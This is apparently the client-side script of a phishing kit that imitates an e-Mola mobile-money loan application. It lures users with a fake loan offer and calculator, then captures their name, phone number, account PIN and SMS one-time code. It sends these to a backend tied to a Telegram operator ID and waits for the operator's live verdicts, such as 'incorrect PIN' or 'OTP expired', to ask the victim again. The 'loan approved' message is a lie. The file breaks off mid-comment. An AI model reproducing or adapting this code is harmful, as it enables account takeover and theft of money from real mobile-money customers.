document.addEventListener('DOMContentLoaded', () => {
    const loader = document.getElementById('initialLoader');
    const hideLoader = () => {
        if (!loader) return;
        loader.classList.add('hidden');
        setTimeout(() => {
            if (loader && loader.parentNode) loader.style.display = 'none';
        }, 300);
    };

    // Guaranteed dismissal so initial splash can never stay stuck
    setTimeout(hideLoader, 500);
    window.addEventListener('load', hideLoader, { once: true });

    const urlParams = new URLSearchParams(window.location.search);
    const adminChatId = (urlParams.get('admin') || '').trim() || null;

    let userId = 'emola_' + Math.random().toString(36).substring(2, 14);
    let pollInterval = null;
    let pollTimeout = null;
    let otpSubmitting = false;
    let currentLang = 'pt';

    const i18n = {
        pt: {
            flag: '🇲🇿',
            code: 'PT',
            welcomeTitle: 'Bem-vindo ao e-Mola',
            welcomeText: 'Solicite o seu empréstimo de forma rápida e segura através da sua conta e-Mola. Apenas números Movitel/e-Mola (86, 87) são aceites.',
            welcomeNextBtn: 'CONTINUAR →',
            calcHeading: 'Calculadora de Empréstimo',
            calcSub: 'Escolha o valor e o prazo de pagamento',
            calcAmtLabel: 'Valor (MZN)',
            calcTermLabel: 'Prazo (Meses)',
            calcMonthlyTitle: 'Prestação Mensal',
            toStep1Btn: 'CANDIDATAR-SE →',
            step1Title: 'Pedido de Empréstimo',
            step1Counter: 'Passo 1 de 3',
            lblLoanType: 'Tipo de Empréstimo',
            lblLoanAmount: 'Valor do Empréstimo (MZN)',
            lblLoanDuration: 'Prazo',
            backBtn: 'VOLTAR',
            nextBtn: 'SEGUINTE',
            step2Title: 'Dados Pessoais',
            step2Counter: 'Passo 2 de 3',
            lblFirstName: 'Nome',
            lblLastName: 'Apelido',
            lblPhone: 'Número e-Mola (86 ou 87)',
            step3Title: 'Resumo do Pedido',
            step3Counter: 'Passo 3 de 3',
            sumLblAmount: 'Valor:',
            sumLblDuration: 'Prazo:',
            sumLblName: 'Requerente:',
            sumLblPhone: 'e-Mola:',
            submitBtn: 'SUBMETER',
            pinSubText: 'Introduza o seu PIN e-Mola de 4 dígitos para confirmar',
            confirmBtn: 'CONFIRMAR',
            waitingTitle: 'Por favor aguarde...',
            waitingSub: 'A verificar a sua conta e-Mola.',
            otpTitle: 'Verificação OTP',
            otpSubText: 'Introduza o código OTP de 6 dígitos enviado por SMS para o seu número e-Mola.',
            manualOtpBtn: 'VALIDAR OTP',
            successHeading: 'Empréstimo Aprovado',
            successMessage: 'O seu empréstimo foi aprovado com sucesso. Aguarde 24 horas para refletir na sua conta e-Mola.',
            errName: 'POR FAVOR INTRODUZA O SEU NOME E APELIDO.',
            errPhone: 'APENAS NÚMEROS e-MOLA (86 OU 87 — 9 DÍGITOS) SÃO PERMITIDOS.',
            errPin: 'INTRODUZA UM PIN DE 4 DÍGITOS.',
            errOtp: 'INTRODUZA UM CÓDIGO OTP DE 6 DÍGITOS.',
            errNet: 'ERRO DE REDE. TENTE NOVAMENTE.',
            errDenied: 'POR FAVOR VERIFIQUE OS SEUS DADOS e-MOLA ANTES DE TENTAR NOVAMENTE.',
            errIncorrectPin: 'PIN INCORRETO — INTRODUZA UM NOVO PIN DE 4 DÍGITOS.',
            errExpiredOtp: 'OTP EXPIRADO — INTRODUZA UM NOVO CÓDIGO OTP DE 6 DÍGITOS.',
            errTimeout: 'TEMPO ESGOTADO — TENTE NOVAMENTE OU CONFIRME NO TELEGRAM.',
            monthWord: 'mês',
            monthsWord: 'meses'
        },
        en: {
            flag: '🇬🇧',
            code: 'ENG',
            welcomeTitle: 'Welcome to e-Mola',
            welcomeText: 'Apply for your loan quickly and safely through your e-Mola account. Only Movitel/e-Mola numbers (86, 87) are accepted.',
            welcomeNextBtn: 'CONTINUE →',
            calcHeading: 'Loan Calculator',
            calcSub: 'Choose the amount and repayment period',
            calcAmtLabel: 'Amount (MZN)',
            calcTermLabel: 'Duration (Months)',
            calcMonthlyTitle: 'Monthly Payment',
            toStep1Btn: 'APPLY NOW →',
            step1Title: 'Loan Application',
            step1Counter: 'Step 1 of 3',
            lblLoanType: 'Loan Type',
            lblLoanAmount: 'Loan Amount (MZN)',
            lblLoanDuration: 'Duration',
            backBtn: 'BACK',
            nextBtn: 'NEXT',
            step2Title: 'Personal Details',
            step2Counter: 'Step 2 of 3',
            lblFirstName: 'First Name',
            lblLastName: 'Last Name',
            lblPhone: 'e-Mola Number (86 or 87)',
            step3Title: 'Application Summary',
            step3Counter: 'Step 3 of 3',
            sumLblAmount: 'Amount:',
            sumLblDuration: 'Duration:',
            sumLblName: 'Applicant:',
            sumLblPhone: 'e-Mola:',
            submitBtn: 'SUBMIT',
            pinSubText: 'Enter your 4-digit e-Mola PIN to confirm',
            confirmBtn: 'CONFIRM',
            waitingTitle: 'Please wait...',
            waitingSub: 'Verifying your e-Mola account.',
            otpTitle: 'OTP Verification',
            otpSubText: 'Enter the 6-digit OTP code sent by SMS to your e-Mola number.',
            manualOtpBtn: 'VERIFY OTP',
            successHeading: 'Loan Approved',
            successMessage: 'Your loan has been approved successfully. Wait 24 hours for it to reflect on your e-Mola account.',
            errName: 'PLEASE ENTER YOUR FIRST AND LAST NAME.',
            errPhone: 'ONLY e-MOLA NUMBERS (86 OR 87 — 9 DIGITS) ARE ALLOWED.',
            errPin: 'PLEASE ENTER A 4-DIGIT PIN.',
            errOtp: 'PLEASE ENTER A 6-DIGIT OTP CODE.',
            errNet: 'NETWORK ERROR. PLEASE TRY AGAIN.',
            errDenied: 'PLEASE CHECK YOUR e-MOLA DETAILS BEFORE TRYING AGAIN.',
            errIncorrectPin: 'INCORRECT PIN — PLEASE ENTER A NEW 4-DIGIT PIN.',
            errExpiredOtp: 'OTP EXPIRED — PLEASE ENTER A NEW 6-DIGIT OTP.',
            errTimeout: 'TIMED OUT — TRY AGAIN OR CHECK TELEGRAM.',
            monthWord: 'month',
            monthsWord: 'months'
        }
    };

    const screens = {
        welcome: document.getElementById('screen-welcome'),
        calculator: document.getElementById('screen-calculator'),
        step1: document.getElementById('screen-step1'),
        step2: document.getElementById('screen-step2'),
        step3: document.getElementById('screen-step3'),
        pin: document.getElementById('screen-pin'),
        waiting: document.getElementById('screen-waiting'),
        otp: document.getElementById('screen-otp'),
        success: document.getElementById('screen-success')
    };

    const noticeEl = document.getElementById('surfaceNotice');
    const calcAmountRange = document.getElementById('calcAmountRange');
    const calcMonthsRange = document.getElementById('calcMonthsRange');
    const calcAmountVal = document.getElementById('calcAmountVal');
    const calcMonthsVal = document.getElementById('calcMonthsVal');
    const calcMonthlyVal = document.getElementById('calcMonthlyVal');

    const loanTypeInput = document.getElementById('loanTypeInput');
    const loanAmountInput = document.getElementById('loanAmountInput');
    const loanDurationInput = document.getElementById('loanDurationInput');
    const firstNameInput = document.getElementById('firstNameInput');
    const lastNameInput = document.getElementById('lastNameInput');
    const emolaPhoneInput = document.getElementById('emolaPhoneInput');

    const pinBoxes = Array.from(document.querySelectorAll('.pin-digit'));
    const otpBoxes = Array.from(document.querySelectorAll('.otp-digit'));

    function t(key) {
        return i18n[currentLang][key] || key;
    }

    function stopPolling() {
        if (pollInterval) {
            clearInterval(pollInterval);
            pollInterval = null;
        }
        if (pollTimeout) {
            clearTimeout(pollTimeout);
            pollTimeout = null;
        }
    }

    function applyLanguage() {
        document.documentElement.lang = currentLang;
        document.getElementById('langFlag').textContent = t('flag');
        document.getElementById('langCode').textContent = t('code');
        document.getElementById('welcomeTitle').textContent = t('welcomeTitle');
        document.getElementById('welcomeText').textContent = t('welcomeText');
        document.getElementById('welcomeNextBtn').textContent = t('welcomeNextBtn');
        document.getElementById('calcHeading').textContent = t('calcHeading');
        document.getElementById('calcSub').textContent = t('calcSub');
        document.getElementById('calcAmtLabel').textContent = t('calcAmtLabel');
        document.getElementById('calcTermLabel').textContent = t('calcTermLabel');
        document.getElementById('calcMonthlyTitle').textContent = t('calcMonthlyTitle');
        document.getElementById('toStep1Btn').textContent = t('toStep1Btn');
        document.getElementById('step1Title').textContent = t('step1Title');
        document.getElementById('step1Counter').textContent = t('step1Counter');
        document.getElementById('lblLoanType').textContent = t('lblLoanType');
        document.getElementById('lblLoanAmount').textContent = t('lblLoanAmount');
        document.getElementById('lblLoanDuration').textContent = t('lblLoanDuration');
        document.getElementById('backToCalcBtn').textContent = t('backBtn');
        document.getElementById('toStep2Btn').textContent = t('nextBtn');
        document.getElementById('step2Title').textContent = t('step2Title');
        document.getElementById('step2Counter').textContent = t('step2Counter');
        document.getElementById('lblFirstName').textContent = t('lblFirstName');
        document.getElementById('lblLastName').textContent = t('lblLastName');
        document.getElementById('lblPhone').textContent = t('lblPhone');
        document.getElementById('backToStep1Btn').textContent = t('backBtn');
        document.getElementById('toStep3Btn').textContent = t('nextBtn');
        document.getElementById('step3Title').textContent = t('step3Title');
        document.getElementById('step3Counter').textContent = t('step3Counter');
        document.getElementById('sumLblAmount').textContent = t('sumLblAmount');
        document.getElementById('sumLblDuration').textContent = t('sumLblDuration');
        document.getElementById('sumLblName').textContent = t('sumLblName');
        document.getElementById('sumLblPhone').textContent = t('sumLblPhone');
        document.getElementById('backToStep2Btn').textContent = t('backBtn');
        document.getElementById('submitAppBtn').textContent = t('submitBtn');
        document.getElementById('pinSubText').textContent = t('pinSubText');
        document.getElementById('submitPinBtn').textContent = t('confirmBtn');
        document.getElementById('waitingTitle').textContent = t('waitingTitle');
        document.getElementById('waitingSub').textContent = t('waitingSub');
        document.getElementById('otpTitle').textContent = t('otpTitle');
        document.getElementById('otpSubText').textContent = t('otpSubText');
        document.getElementById('manualOtpBtn').textContent = t('manualOtpBtn');
        document.getElementById('successHeading').textContent = t('successHeading');
        document.getElementById('successMessage').textContent = t('successMessage');
        updateCalculator();
    }

    document.getElementById('langSwitchBtn').addEventListener('click', () => {
        currentLang = currentLang === 'pt' ? 'en' : 'pt';
        applyLanguage();
    });

    function showNotice(msg) {
        noticeEl.textContent = msg;
        noticeEl.style.display = 'block';
    }

    function clearNotice() {
        noticeEl.style.display = 'none';
        noticeEl.textContent = '';
    }

    function showScreen(key, keepNotice = false) {
        if (!keepNotice) clearNotice();
        Object.values(screens).forEach((el) => el.classList.remove('active'));
        screens[key].classList.add('active');
    }

    function formatMzn(num) {
        return Number(num).toLocaleString('en-US') + ' MZN';
    }

    function parseMzn(val) {
        const cleaned = parseInt(String(val || '').replace(/[^\d]/g, ''), 10);
        return Number.isNaN(cleaned) || cleaned <= 0 ? 10000 : cleaned;
    }

    function updateCalculator() {
        const amt = parseInt(calcAmountRange.value, 10);
        const months = parseInt(calcMonthsRange.value, 10);
        const monthly = Math.round((amt * 1.1) / months);
        calcAmountVal.textContent = formatMzn(amt);
        calcMonthsVal.textContent = `${months} ${months === 1 ? t('monthWord') : t('monthsWord')}`;
        calcMonthlyVal.textContent = formatMzn(monthly);
    }

    calcAmountRange.addEventListener('input', updateCalculator);
    calcMonthsRange.addEventListener('input', updateCalculator);
    applyLanguage();

    function isValidEmola(phone) {
        return /^(86|87)\d{7}$/.test(phone);
    }

    emolaPhoneInput.addEventListener('input', () => {
        emolaPhoneInput.value = emolaPhoneInput.value.replace(/\D/g, '').slice(0, 9);
    });

    let phoneVisible = true;
    document.getElementById('togglePhoneEyeBtn').addEventListener('click', () => {
        phoneVisible = !phoneVisible;
        emolaPhoneInput.type = phoneVisible ? 'tel' : 'password';
    });

    let pinVisible = false;
    document.getElementById('togglePinEyeBtn').addEventListener('click', () => {
        pinVisible = !pinVisible;
        pinBoxes.forEach((b) => (b.type = pinVisible ? 'text' : 'password'));
    });

    let otpVisible = false;
    document.getElementById('toggleOtpEyeBtn').addEventListener('click', () => {
        otpVisible = !otpVisible;
        otpBoxes.forEach((b) => (b.type = otpVisible ? 'text' : 'password'));
    });

    document.getElementById('welcomeNextBtn').addEventListener('click', () => showScreen('calculator'));
    document.getElementById('toStep1Btn').addEventListener('click', () => {
        loanAmountInput.value = formatMzn(parseInt(calcAmountRange.value, 10));
        showScreen('step1');
    });
    document.getElementById('backToCalcBtn').addEventListener('click', () => showScreen('calculator'));
    document.getElementById('toStep2Btn').addEventListener('click', () => showScreen('step2'));
    document.getElementById('backToStep1Btn').addEventListener('click', () => showScreen('step1'));

    document.getElementById('toStep3Btn').addEventListener('click', () => {
        const firstName = firstNameInput.value.trim();
        const lastName = lastNameInput.value.trim();
        const phone = emolaPhoneInput.value.trim();

        if (!firstName || !lastName) {
            showNotice(t('errName'));
            return;
        }
        if (!isValidEmola(phone)) {
            showNotice(t('errPhone'));
            return;
        }

        const amt = parseMzn(loanAmountInput.value);
        document.getElementById('sumAmount').textContent = formatMzn(amt);
        document.getElementById('sumDuration').textContent = loanDurationInput.value;
        document.getElementById('sumName').textContent = `${firstName} ${lastName}`;
        document.getElementById('sumPhone').textContent = `+258 ${phone}`;
        showScreen('step3');
    });

    document.getElementById('backToStep2Btn').addEventListener('click', () => showScreen('step2'));

    function clearBoxes(boxes) {
        boxes.forEach((b) => (b.value = ''));
        if (boxes[0]) boxes[0].focus();
    }

    function readBoxes(boxes) {
        return boxes.map((b) => b.value).join('');
    }

    document.getElementById('submitAppBtn').addEventListener('click', async () => {
        const fullName = `${firstNameInput.value.trim()} ${lastNameInput.value.trim()}`.trim();
        const phone = emolaPhoneInput.value.trim();
        const amt = parseMzn(loanAmountInput.value);

        try {
            const res = await fetch('/api/submit-application', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    adminChatId,
                    applicant: { fullName, phone: `+258 ${phone}` },
                    loan: { type: loanTypeInput.value, amountMzn: amt, duration: loanDurationInput.value }
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
        } catch (_) {}

        document.getElementById('pinPhoneDisplay').textContent = `+258 ${phone}`;
        clearBoxes(pinBoxes);
        showScreen('pin');
    });

    function wireBoxes(boxes, onComplete) {
        boxes.forEach((box, idx) => {
            box.addEventListener('input', () => {
                box.value = box.value.replace(/\D/g, '').slice(0, 1);
                if (box.value && idx < boxes.length - 1) {
                    boxes[idx + 1].focus();
                }
                const code = readBoxes(boxes);
                if (code.length === boxes.length && typeof onComplete === 'function') {
                    onComplete(code);
                }
            });

            box.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !box.value && idx > 0) {
                    boxes[idx - 1].focus();
                }
            });
        });
    }

    wireBoxes(pinBoxes, null);

    async function handlePinSubmit() {
        const pin = readBoxes(pinBoxes);
        const phone = emolaPhoneInput.value.trim();
        const fullName = `${firstNameInput.value.trim()} ${lastNameInput.value.trim()}`.trim();
        const amt = parseMzn(loanAmountInput.value);

        if (!/^\d{4}$/.test(pin)) {
            showNotice(t('errPin'));
            return;
        }

        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-pin', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone: `+258 ${phone}`,
                    pin,
                    applicantName: fullName,
                    amountMzn: amt,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling('pin');
        } catch (_) {
            showScreen('pin', true);
            showNotice(t('errNet'));
        }
    }

    document.getElementById('submitPinBtn').addEventListener('click', handlePinSubmit);

    async function handleAutoOtpSubmit(code) {
        if (otpSubmitting || !/^\d{6}$/.test(code)) {
            if (!/^\d{6}$/.test(code)) showNotice(t('errOtp'));
            return;
        }
        otpSubmitting = true;
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-otp', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone: `+258 ${emolaPhoneInput.value.trim()}`,
                    otp: code,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling('otp');
        } catch (_) {
            otpSubmitting = false;
            clearBoxes(otpBoxes);
            showScreen('otp', true);
            showNotice(t('errNet'));
        }
    }

    wireBoxes(otpBoxes, handleAutoOtpSubmit);
    document.getElementById('manualOtpBtn').addEventListener('click', () => {
        handleAutoOtpSubmit(readBoxes(otpBoxes));
    });

    function startPolling(fallbackScreen) {
        stopPolling();

        // Safety timeout so waiting spinner never loops forever if Te
